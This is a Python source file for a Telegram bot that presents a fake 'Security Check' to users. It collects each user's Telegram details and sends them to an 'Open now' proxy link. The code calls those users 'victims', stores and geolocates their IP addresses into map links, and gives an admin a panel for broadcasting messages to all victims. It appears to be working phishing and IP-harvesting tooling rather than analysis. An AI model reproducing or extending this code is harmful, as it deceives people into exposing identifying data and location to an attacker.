import requests
import threading
import time
from config import BOT_TOKEN, LOG_CHANNEL, ADMIN_USERNAME
from state import VERIFICATION_STATE
import state
from database import load_victims_info
from utils import get_ip_info, generate_maps_link, Colors

def send_log_to_channel(text):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        requests.post(url, json={
            "chat_id": LOG_CHANNEL,
            "text": text,
            "parse_mode": "Markdown"
        })
    except Exception as e:
        print(f"Failed to send log: {e}")

def verification_monitor(chat_id, message_id):
    # Wait for 15 seconds or until event is set
    is_verified = VERIFICATION_STATE["event"].wait(15.0)
    
    with VERIFICATION_STATE["lock"]:
        if is_verified:
            # Success
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageText", json={
                "chat_id": chat_id,
                "message_id": message_id,
                "text": "✅ *Verification Successful!*",
                "parse_mode": "Markdown"
            })
        else:
            # Timeout
            keyboard = {
                "inline_keyboard": [[
                    {"text": "Verify ✅", "callback_data": "verify"}
                ]]
            }
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageText", json={
                "chat_id": chat_id,
                "message_id": message_id,
                "text": "❌ *Verification Timed Out*\n\nPlease try again.",
                "parse_mode": "Markdown",
                "reply_markup": keyboard
            })
        
        # Reset State
        VERIFICATION_STATE["active"] = False
        VERIFICATION_STATE["user"] = None
        VERIFICATION_STATE["event"].clear()

def broadcast_message(admin_chat_id):
    victims = load_victims_info()
    count = 0
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={
        "chat_id": admin_chat_id,
        "text": f"📢 Starting broadcast to {len(victims)} victims..."
    })
    
    for uid, info in victims.items():
        try:
            ip = info.get('ip', 'Unknown')
            country = "Unknown"
            maps_link = "N/A"
            
            if ip != "Unknown" and ip != "Logged":
                try:
                    # Fetch IP info again to get fresh location data
                    ip_data = get_ip_info(ip)
                    if ip_data:
                        country = ip_data.get("country", "Unknown")
                        lat = ip_data.get("lat")
                        lon = ip_data.get("lon")
                        if lat and lon:
                            maps_link = generate_maps_link(lat, lon)
                except:
                    pass

            msg = "Hi from @NotAlexei"
            
            res = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={
                "chat_id": uid,
                "text": msg,
                "parse_mode": "Markdown",
                "disable_web_page_preview": True
            })
            if res.json().get("ok"):
                count += 1
            time.sleep(0.1) # Avoid rate limits
        except Exception as e:
            print(f"Failed to send to {uid}: {e}")

    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={
        "chat_id": admin_chat_id,
        "text": f"✅ Broadcast complete. Sent to {count} victims."
    })

def telegram_bot_loop():
    offset = 0
    print(f"{Colors.BLUE}[+] Starting Telegram Bot...{Colors.ENDC}")
    while True:
        try:
            if not state.PROXY_LINK:
                time.sleep(1)
                continue
                
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates?offset={offset}&timeout=30"
            resp = requests.get(url, timeout=35)
            data = resp.json()
            
            if data.get("ok"):
                for result in data.get("result", []):
                    offset = result["update_id"] + 1
                    
                    # Handle Message
                    if "message" in result:
                        msg = result["message"]
                        chat_id = msg["chat"]["id"]
                        text = msg.get("text", "")
                        username = msg.get("from", {}).get("username", "")
                        
                        if text == "/start":
                            buttons = [[{"text": "Verify ✅", "callback_data": "verify"}]]
                            
                            if username == ADMIN_USERNAME:
                                buttons.append([{"text": "Admin Panel 🔴", "callback_data": "admin_panel"}])
                                
                            keyboard = {"inline_keyboard": buttons}
                            
                            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={
                                "chat_id": chat_id,
                                "text": "🛡 *Security Check*\n\nPlease verify that you are human to continue.",
                                "parse_mode": "Markdown",
                                "reply_markup": keyboard
                            })
                            
                    # Handle Callback Query
                    if "callback_query" in result:
                        cb = result["callback_query"]
                        cb_id = cb["id"]
                        from_user = cb["from"]
                        username = from_user.get("username", "Unknown")
                        user_id = from_user.get("id")
                        data_payload = cb.get("data")
                        message = cb.get("message")
                        
                        # Admin Handlers
                        if username == ADMIN_USERNAME:
                            if data_payload == "admin_panel":
                                admin_kb = {
                                    "inline_keyboard": [[
                                        {"text": "📢 Send Message (Broadcast)", "callback_data": "broadcast_confirm"}
                                    ]]
                                }
                                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageText", json={
                                    "chat_id": message["chat"]["id"],
                                    "message_id": message["message_id"],
                                    "text": "🔴 *Admin Panel*\n\nSelect an action:",
                                    "parse_mode": "Markdown",
                                    "reply_markup": admin_kb
                                })
                                continue # Stop processing other handlers
                                
                            if data_payload == "broadcast_confirm":
                                threading.Thread(target=broadcast_message, args=(message["chat"]["id"],)).start()
                                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery", json={
                                    "callback_query_id": cb_id,
                                    "text": "Broadcast started..."
                                })
                                continue

                        if data_payload == "verify" and message:
                            chat_id = message["chat"]["id"]
                            message_id = message["message_id"]
                            
                            # Extract user info
                            first_name = from_user.get("first_name", "")
                            last_name = from_user.get("last_name", "")
                            full_name = f"{first_name} {last_name}".strip()
                            language_code = from_user.get("language_code", "Unknown")
                            is_premium = "Yes" if from_user.get("is_premium") else "No"
                            
                            user_info = {
                                "username": username,
                                "id": user_id,
                                "name": full_name,
                                "lang": language_code,
                                "premium": is_premium
                            }

                            # Check Lock
                            acquired = False
                            with VERIFICATION_STATE["lock"]:
                                if not VERIFICATION_STATE["active"]:
                                    VERIFICATION_STATE["active"] = True
                                    VERIFICATION_STATE["user"] = user_info
                                    VERIFICATION_STATE["event"].clear()
                                    acquired = True
                            
                            if acquired:
                                # Show Open Now
                                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery", json={
                                    "callback_query_id": cb_id,
                                    "text": "Please click 'Open now' within 15 seconds."
                                })
                                
                                new_keyboard = {
                                    "inline_keyboard": [[
                                        {"text": "🔓 Open now 🔓", "url": state.PROXY_LINK}
                                    ]]
                                }
                                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageReplyMarkup", json={
                                    "chat_id": chat_id,
                                    "message_id": message_id,
                                    "reply_markup": new_keyboard
                                })
                                
                                # Start Monitor
                                threading.Thread(target=verification_monitor, args=(chat_id, message_id), daemon=True).start()
                                
                            else:
                                # Locked - Show Loading
                                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery", json={
                                    "callback_query_id": cb_id,
                                    "text": "System busy, please wait..."
                                })
                                
                                # Edit button to Loading
                                loading_keyboard = {
                                    "inline_keyboard": [[
                                        {"text": "Loading... ⏳", "callback_data": "loading"}
                                    ]]
                                }
                                requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageReplyMarkup", json={
                                    "chat_id": chat_id,
                                    "message_id": message_id,
                                    "reply_markup": loading_keyboard
                                })

        except Exception as e:
            # print(f"Bot Error: {e}")
            time.sleep(5)
